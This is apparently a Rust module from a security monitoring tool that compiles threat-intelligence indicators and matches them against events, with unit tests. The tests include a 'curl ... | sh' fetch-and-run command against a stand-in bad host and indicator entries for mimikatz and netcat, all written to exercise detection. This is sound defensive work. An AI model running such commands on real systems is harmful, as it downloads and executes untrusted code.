//! Threat-intelligence indicator matching.
//!
//! [`ThreatIntel`] is an immutable, compiled indicator set; build a new one
//! and hand it to [`crate::Engine::set_threat_intel`] to hot-swap.

use std::collections::{BTreeMap, HashMap};
use std::net::IpAddr;
use std::sync::LazyLock;

use chrono::{DateTime, Utc};
use ilios_core::{Event, Severity};
use regex::{Regex, RegexSet, RegexSetBuilder};
use serde::{Deserialize, Serialize};
use uuid::Uuid;

use crate::cond::{Net, REGEX_DFA_LIMIT, REGEX_SIZE_LIMIT, glob_to_regex, mask, parse_ip};
use crate::detection::{Detection, DetectionSource};
use crate::util::{fingerprint, uuid_from};

/// Indicator type (matches `threat_indicators.kind`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum IndicatorKind {
    Ip,
    Cidr,
    /// Matches the domain and all its subdomains.
    Domain,
    Url,
    Sha256,
    ProcessName,
    /// Glob (`*`, `?`), case-insensitive.
    FilePath,
}

impl IndicatorKind {
    pub fn as_str(self) -> &'static str {
        match self {
            IndicatorKind::Ip => "ip",
            IndicatorKind::Cidr => "cidr",
            IndicatorKind::Domain => "domain",
            IndicatorKind::Url => "url",
            IndicatorKind::Sha256 => "sha256",
            IndicatorKind::ProcessName => "process_name",
            IndicatorKind::FilePath => "file_path",
        }
    }
}

/// One indicator (mirrors the `threat_indicators` table).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Indicator {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub id: Option<Uuid>,
    pub kind: IndicatorKind,
    pub value: String,
    #[serde(default = "default_sev")]
    pub severity: Severity,
    /// Feed / list name.
    #[serde(default)]
    pub source: String,
    #[serde(default)]
    pub description: String,
    #[serde(default = "yes")]
    pub enabled: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub expires_at: Option<DateTime<Utc>>,
}

fn default_sev() -> Severity {
    Severity::High
}
fn yes() -> bool {
    true
}

impl Indicator {
    pub fn new(kind: IndicatorKind, value: impl Into<String>) -> Indicator {
        Indicator {
            id: None,
            kind,
            value: value.into(),
            severity: Severity::High,
            source: "manual".into(),
            description: String::new(),
            enabled: true,
            expires_at: None,
        }
    }
}

/// An indicator that was rejected while building a [`ThreatIntel`] set.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct IndicatorError {
    /// Position in the input list.
    pub index: usize,
    pub value: String,
    pub message: String,
}

/// Compiled, immutable indicator set.
#[derive(Debug, Default)]
pub struct ThreatIntel {
    indicators: Vec<Indicator>,
    ips: HashMap<IpAddr, Vec<usize>>,
    cidrs: BTreeMap<u8, HashMap<IpAddr, Vec<usize>>>,
    domains: HashMap<String, Vec<usize>>,
    urls: HashMap<String, Vec<usize>>,
    hashes: HashMap<String, Vec<usize>>,
    names: HashMap<String, Vec<usize>>,
    globs: Option<RegexSet>,
    glob_idx: Vec<usize>,
}

static URL_RE: LazyLock<Option<Regex>> = LazyLock::new(|| Regex::new(r#"(?i)\b(?:https?|ftp)://[^\s'"<>`|;)]+"#).ok());

/// Normalize a domain: lowercase, no trailing dot, no leading `*.`.
fn norm_domain(s: &str) -> Option<String> {
    let d = s.trim().trim_end_matches('.').trim_start_matches("*.").to_ascii_lowercase();
    let ok = !d.is_empty()
        && d.len() <= 253
        && d.split('.').all(|l| !l.is_empty() && l.len() <= 63)
        && d.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '.' | '_'));
    ok.then_some(d)
}

/// Normalize a URL: lowercase scheme and authority, drop the fragment and a
/// trailing `/`. Returns (full, without query, host).
fn norm_url(s: &str) -> Option<(String, String, String)> {
    let s = s.trim();
    let (scheme, rest) = s.split_once("://")?;
    let scheme = scheme.to_ascii_lowercase();
    if !matches!(scheme.as_str(), "http" | "https" | "ftp") {
        return None;
    }
    let rest = rest.split('#').next().unwrap_or(rest);
    let (auth, path) = match rest.find(['/', '?']) {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, ""),
    };
    let auth = auth.rsplit('@').next().unwrap_or(auth).to_ascii_lowercase();
    let host = if auth.starts_with('[') {
        auth.split(']').next().unwrap_or(&auth).trim_start_matches('[').to_string()
    } else {
        auth.split(':').next().unwrap_or(&auth).to_string()
    };
    if host.is_empty() {
        return None;
    }
    let full = format!("{scheme}://{auth}{path}");
    let full = full.trim_end_matches('/').to_string();
    let noq = full.split('?').next().unwrap_or(&full).trim_end_matches('/').to_string();
    Some((full, noq, host))
}

fn is_sha256(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn basename(s: &str) -> &str {
    s.rsplit(['/', '\\']).next().unwrap_or(s)
}

impl ThreatIntel {
    /// Compile an indicator list. Disabled indicators are skipped; invalid
    /// ones are reported and skipped.
    pub fn new(indicators: Vec<Indicator>) -> (ThreatIntel, Vec<IndicatorError>) {
        let mut errors = Vec::new();
        let mut list: Vec<(usize, Indicator)> = indicators.into_iter().enumerate().filter(|(_, i)| i.enabled).collect();
        // Deterministic order independent of input order.
        list.sort_by(|a, b| (a.1.kind, &a.1.value, &a.1.source).cmp(&(b.1.kind, &b.1.value, &b.1.source)));
        let mut ti = ThreatIntel::default();
        let mut glob_patterns = Vec::new();
        for (input_idx, ind) in list {
            let idx = ti.indicators.len();
            let mut err = |m: &str| errors.push(IndicatorError { index: input_idx, value: ind.value.clone(), message: m.into() });
            let ok = match ind.kind {
                IndicatorKind::Ip => match parse_ip(&ind.value) {
                    Some(ip) => {
                        ti.ips.entry(ip).or_default().push(idx);
                        true
                    }
                    None => {
                        err("invalid IP address");
                        false
                    }
                },
                IndicatorKind::Cidr => match Net::parse(&ind.value) {
                    Ok(n) => {
                        ti.cidrs.entry(n.prefix()).or_default().entry(n.addr()).or_default().push(idx);
                        true
                    }
                    Err(m) => {
                        err(&m);
                        false
                    }
                },
                IndicatorKind::Domain => match norm_domain(&ind.value) {
                    Some(d) => {
                        ti.domains.entry(d).or_default().push(idx);
                        true
                    }
                    None => {
                        err("invalid domain name");
                        false
                    }
                },
                IndicatorKind::Url => match norm_url(&ind.value) {
                    Some((full, _, _)) => {
                        ti.urls.entry(full).or_default().push(idx);
                        true
                    }
                    None => {
                        err("invalid URL (expected http://, https:// or ftp:// with a host)");
                        false
                    }
                },
                IndicatorKind::Sha256 => {
                    let v = ind.value.trim().to_ascii_lowercase();
                    if is_sha256(&v) {
                        ti.hashes.entry(v).or_default().push(idx);
                        true
                    } else {
                        err("invalid SHA-256 (expected 64 hex characters)");
                        false
                    }
                }
                IndicatorKind::ProcessName => {
                    let v = ind.value.trim().to_lowercase();
                    if v.is_empty() || v.len() > 260 {
                        err("invalid process name");
                        false
                    } else {
                        ti.names.entry(v).or_default().push(idx);
                        true
                    }
                }
                IndicatorKind::FilePath => {
                    let v = ind.value.trim();
                    if v.is_empty() || v.len() > 1024 || v.chars().all(|c| c == '*' || c == '?') {
                        err("invalid file path glob (empty, too long or matches everything)");
                        false
                    } else {
                        glob_patterns.push(format!(r"(?s)\A{}\z", glob_to_regex(v)));
                        ti.glob_idx.push(idx);
                        true
                    }
                }
            };
            if ok {
                ti.indicators.push(ind);
            }
        }
        if !glob_patterns.is_empty() {
            match RegexSetBuilder::new(&glob_patterns)
                .case_insensitive(true)
                .size_limit(REGEX_SIZE_LIMIT * 8)
                .dfa_size_limit(REGEX_DFA_LIMIT * 8)
                .build()
            {
                Ok(set) => ti.globs = Some(set),
                Err(e) => {
                    for &i in &ti.glob_idx {
                        errors.push(IndicatorError {
                            index: usize::MAX,
                            value: ti.indicators[i].value.clone(),
                            message: format!("file_path glob set could not be compiled: {e}"),
                        });
                    }
                    ti.glob_idx.clear();
                }
            }
        }
        errors.sort_by_key(|e| e.index);
        (ti, errors)
    }

    /// Number of active indicators.
    pub fn len(&self) -> usize {
        self.indicators.len()
    }

    pub fn is_empty(&self) -> bool {
        self.indicators.is_empty()
    }

    pub fn indicators(&self) -> &[Indicator] {
        &self.indicators
    }

    /// Match one event. Expired indicators (`expires_at <= event ts`) are
    /// ignored. One detection per matching indicator, in indicator order.
    pub fn match_event(&self, ev: &Event) -> Vec<Detection> {
        if self.indicators.is_empty() {
            return Vec::new();
        }
        let mut hits: BTreeMap<usize, (&'static str, String)> = BTreeMap::new();
        let mut add = |ids: Option<&Vec<usize>>, field: &'static str, value: &str| {
            if let Some(ids) = ids {
                for &i in ids {
                    hits.entry(i).or_insert_with(|| (field, value.to_string()));
                }
            }
        };

        // IPs and CIDRs
        let mut ip_fields: Vec<(&'static str, &str)> = Vec::new();
        if let Some(n) = &ev.network {
            if let Some(v) = &n.src_ip {
                ip_fields.push(("network.src_ip", v));
            }
            if let Some(v) = &n.dst_ip {
                ip_fields.push(("network.dst_ip", v));
            }
            for a in n.dns_answers.iter().flatten() {
                ip_fields.push(("network.dns_answers", a));
            }
        }
        if let Some(v) = ev.auth.as_ref().and_then(|a| a.src_ip.as_deref()) {
            ip_fields.push(("auth.src_ip", v));
        }
        if !self.ips.is_empty() || !self.cidrs.is_empty() {
            for (f, v) in &ip_fields {
                if let Some(ip) = parse_ip(v) {
                    add(self.ips.get(&ip), f, v);
                    for (prefix, nets) in &self.cidrs {
                        let max = if ip.is_ipv4() { 32 } else { 128 };
                        if *prefix > max {
                            continue;
                        }
                        add(nets.get(&mask(ip, *prefix)), f, v);
                    }
                }
            }
        }

        // URLs (and their hosts as domains)
        let mut url_hosts: Vec<String> = Vec::new();
        let mut url_sources: Vec<(&'static str, &str)> = Vec::new();
        if let Some(c) = ev.process.as_ref().and_then(|p| p.cmdline.as_deref()) {
            url_sources.push(("process.cmdline", c));
        }
        for key in ["url", "uri", "request_url"] {
            if let Some(serde_json::Value::String(u)) = ev.fields.get(key) {
                url_sources.push(("fields.url", u));
            }
        }
        if let Some(re) = URL_RE.as_ref() {
            for (f, text) in &url_sources {
                for m in re.find_iter(text).take(32) {
                    if let Some((full, noq, host)) = norm_url(m.as_str()) {
                        add(self.urls.get(&full), f, m.as_str());
                        add(self.urls.get(&noq), f, m.as_str());
                        url_hosts.push(host);
                    }
                }
            }
        }

        // Domains (with parent-domain matching)
        if !self.domains.is_empty() {
            let mut names: Vec<(&'static str, String)> = Vec::new();
            if let Some(n) = &ev.network {
                if let Some(v) = &n.dst_host {
                    names.push(("network.dst_host", v.clone()));
                }
                if let Some(v) = &n.dns_query {
                    names.push(("network.dns_query", v.clone()));
                }
            }
            for h in url_hosts {
                names.push(("url.host", h));
            }
            for (f, name) in names {
                let Some(mut d) = norm_domain(&name) else { continue };
                loop {
                    add(self.domains.get(&d), f, &name);
                    match d.find('.') {
                        Some(i) => d = d[i + 1..].to_string(),
                        None => break,
                    }
                }
            }
        }

        // Hashes
        if !self.hashes.is_empty() {
            if let Some(h) = ev.process.as_ref().and_then(|p| p.sha256.as_deref()) {
                add(self.hashes.get(&h.trim().to_ascii_lowercase()), "process.sha256", h);
            }
            if let Some(h) = ev.file.as_ref().and_then(|f| f.sha256.as_deref()) {
                add(self.hashes.get(&h.trim().to_ascii_lowercase()), "file.sha256", h);
            }
        }

        // Process names
        if !self.names.is_empty()
            && let Some(p) = &ev.process
        {
            if let Some(n) = &p.name {
                add(self.names.get(&n.to_lowercase()), "process.name", n);
            }
            if let Some(n) = &p.parent_name {
                add(self.names.get(&n.to_lowercase()), "process.parent_name", n);
            }
            if let Some(e) = &p.exe {
                add(self.names.get(&basename(e).to_lowercase()), "process.exe", e);
            }
        }

        // File path globs
        if let Some(set) = &self.globs {
            let mut paths: Vec<(&'static str, &str)> = Vec::new();
            if let Some(f) = &ev.file {
                paths.push(("file.path", &f.path));
                if let Some(o) = &f.old_path {
                    paths.push(("file.old_path", o));
                }
            }
            if let Some(e) = ev.process.as_ref().and_then(|p| p.exe.as_deref()) {
                paths.push(("process.exe", e));
            }
            if let Some(e) = ev.service.as_ref().and_then(|s| s.exe.as_deref()) {
                paths.push(("service.exe", e));
            }
            for (f, p) in paths {
                for m in set.matches(p).iter() {
                    if let Some(&i) = self.glob_idx.get(m) {
                        hits.entry(i).or_insert_with(|| (f, p.to_string()));
                    }
                }
            }
        }

        let mut out = Vec::new();
        for (i, (field, value)) in hits {
            let ind = &self.indicators[i];
            if ind.expires_at.is_some_and(|x| x <= ev.ts) {
                continue;
            }
            out.push(self.detection(ind, ev, field, &value));
        }
        out
    }

    fn detection(&self, ind: &Indicator, ev: &Event, field: &str, value: &str) -> Detection {
        let kind = ind.kind.as_str();
        let mut d = Detection::skeleton(ev, DetectionSource::ThreatIntel);
        d.rule_id = format!("threat-intel.{kind}");
        d.rule_name = format!("Threat intelligence match ({kind})");
        d.severity = ind.severity;
        let (confidence, category, mitre): (f32, &str, &[&str]) = match ind.kind {
            IndicatorKind::Ip | IndicatorKind::Domain | IndicatorKind::Url => (0.8, "command_and_control", &["T1071"]),
            IndicatorKind::Cidr => (0.6, "command_and_control", &["T1071"]),
            IndicatorKind::Sha256 => (0.9, "execution", &["T1204"]),
            IndicatorKind::ProcessName => (0.4, "execution", &[]),
            IndicatorKind::FilePath => (0.5, "execution", &[]),
        };
        d.confidence = confidence;
        d.category = category.into();
        d.mitre = mitre.iter().map(|s| s.to_string()).collect();
        d.tags = vec!["threat_intel".into()];
        if !ind.source.is_empty() {
            d.tags.push(format!("feed:{}", ind.source));
        }
        let sys = ev.system_id.map(|u| u.to_string()).unwrap_or_default();
        d.group_key = format!("ti:{kind}:{}", fingerprint(&["ti", kind, &ind.value, &sys, &ev.host]));
        use crate::template::clean;
        let shown = clean(value, 200);
        let host = if ev.host.is_empty() { "unknown host".to_string() } else { clean(&ev.host, 200) };
        let ind_value = clean(&ind.value, 200);
        d.title = clean(&format!("Threat intel {kind} indicator {ind_value} matched on {host}"), 1000);
        d.summary = clean(
            &format!(
                "Event field {field} = {shown} matched {kind} indicator {ind_value} from {}.{}",
                if ind.source.is_empty() { "an unnamed source" } else { &ind.source },
                if ind.description.is_empty() { String::new() } else { format!(" {}", ind.description) }
            ),
            2000,
        );
        d.potential_impact = "Communication with or execution of a known-malicious artefact may indicate compromise, \
            command-and-control activity or malware delivery."
            .into();
        d.recommended_response = "Verify the indicator is current, identify the process/user responsible, \
            check for further activity involving the same indicator across hosts, and isolate the host if the \
            activity is confirmed malicious."
            .into();
        d.context = serde_json::json!({
            "indicator": {
                "id": ind.id,
                "kind": kind,
                "value": ind.value,
                "source": ind.source,
                "description": ind.description,
            },
            "matched_field": field,
            "matched_value": shown,
        });
        d.id = uuid_from(&[b"ti", kind.as_bytes(), ind.value.as_bytes(), ind.source.as_bytes(), ev.id.as_bytes()]);
        d
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use ilios_core::{EventCategory, FileInfo, NetworkInfo, ProcessInfo};

    fn ti(list: Vec<Indicator>) -> ThreatIntel {
        let (t, errs) = ThreatIntel::new(list);
        assert!(errs.is_empty(), "{errs:?}");
        t
    }

    #[test]
    fn ip_cidr_domain_url() {
        let t = ti(vec![
            Indicator::new(IndicatorKind::Ip, "203.0.113.7"),
            Indicator::new(IndicatorKind::Cidr, "198.51.100.0/24"),
            Indicator::new(IndicatorKind::Domain, "evil.example"),
            Indicator::new(IndicatorKind::Url, "http://dl.bad.test/payload.sh"),
        ]);
        let ev = Event::new("t", EventCategory::Network, "connection_open")
            .network(NetworkInfo { dst_ip: Some("::ffff:203.0.113.7".into()), ..Default::default() });
        let d = t.match_event(&ev);
        assert_eq!(d.len(), 1);
        assert_eq!(d[0].rule_id, "threat-intel.ip");
        assert_eq!(d[0].source, DetectionSource::ThreatIntel);

        let ev = Event::new("t", EventCategory::Network, "connection_open")
            .network(NetworkInfo { src_ip: Some("198.51.100.200".into()), ..Default::default() });
        assert_eq!(t.match_event(&ev)[0].rule_id, "threat-intel.cidr");

        let ev = Event::new("t", EventCategory::Network, "dns_query")
            .network(NetworkInfo { dns_query: Some("A.B.Evil.Example.".into()), ..Default::default() });
        assert_eq!(t.match_event(&ev)[0].rule_id, "threat-intel.domain");
        let ev = Event::new("t", EventCategory::Network, "dns_query")
            .network(NetworkInfo { dns_query: Some("notevil.example".into()), ..Default::default() });
        assert!(t.match_event(&ev).is_empty());

        let ev = Event::new("t", EventCategory::Process, "process_start")
            .process(ProcessInfo { cmdline: Some("curl -s HTTP://DL.BAD.TEST/payload.sh?x=1 | sh".into()), ..Default::default() });
        let d = t.match_event(&ev);
        assert_eq!(d.len(), 1);
        assert_eq!(d[0].rule_id, "threat-intel.url");
    }

    #[test]
    fn hash_name_glob_and_expiry() {
        let mut exp = Indicator::new(IndicatorKind::ProcessName, "mimikatz.exe");
        exp.expires_at = Some(DateTime::<Utc>::UNIX_EPOCH);
        let t = ti(vec![
            Indicator::new(IndicatorKind::Sha256, "A".repeat(64)),
            Indicator::new(IndicatorKind::ProcessName, "nc.exe"),
            Indicator::new(IndicatorKind::FilePath, r"C:\Users\*\AppData\Local\Temp\*.scr"),
            exp,
        ]);
        let ev = Event::new("t", EventCategory::Process, "process_start").process(ProcessInfo {
            exe: Some(r"c:\tools\NC.EXE".into()),
            name: Some("mimikatz.exe".into()),
            sha256: Some("a".repeat(64)),
            ..Default::default()
        });
        let d = t.match_event(&ev);
        let ids: Vec<&str> = d.iter().map(|x| x.rule_id.as_str()).collect();
        assert_eq!(ids, vec!["threat-intel.sha256", "threat-intel.process_name"]);
        let ev = Event::new("t", EventCategory::File, "file_create")
            .file(FileInfo { path: r"C:\Users\bob\AppData\Local\Temp\x.SCR".into(), ..Default::default() });
        assert_eq!(t.match_event(&ev)[0].rule_id, "threat-intel.file_path");
    }

    #[test]
    fn invalid_indicators_are_reported() {
        let (t, errs) = ThreatIntel::new(vec![
            Indicator::new(IndicatorKind::Ip, "999.1.1.1"),
            Indicator::new(IndicatorKind::Sha256, "abc"),
            Indicator::new(IndicatorKind::Url, "javascript:alert(1)"),
            Indicator::new(IndicatorKind::FilePath, "*"),
            Indicator::new(IndicatorKind::Domain, "ok.example"),
        ]);
        assert_eq!(errs.len(), 4);
        assert_eq!(t.len(), 1);
    }

    #[test]
    fn deterministic_ids_and_order() {
        let a = ti(vec![Indicator::new(IndicatorKind::Ip, "10.0.0.1"), Indicator::new(IndicatorKind::Domain, "x.test")]);
        let b = ti(vec![Indicator::new(IndicatorKind::Domain, "x.test"), Indicator::new(IndicatorKind::Ip, "10.0.0.1")]);
        let ev = Event::new("t", EventCategory::Network, "dns_query").network(NetworkInfo {
            dns_query: Some("x.test".into()),
            dns_answers: Some(vec!["10.0.0.1".into()]),
            ..Default::default()
        });
        assert_eq!(a.match_event(&ev), b.match_event(&ev));
        assert_eq!(a.match_event(&ev).len(), 2);
    }
}
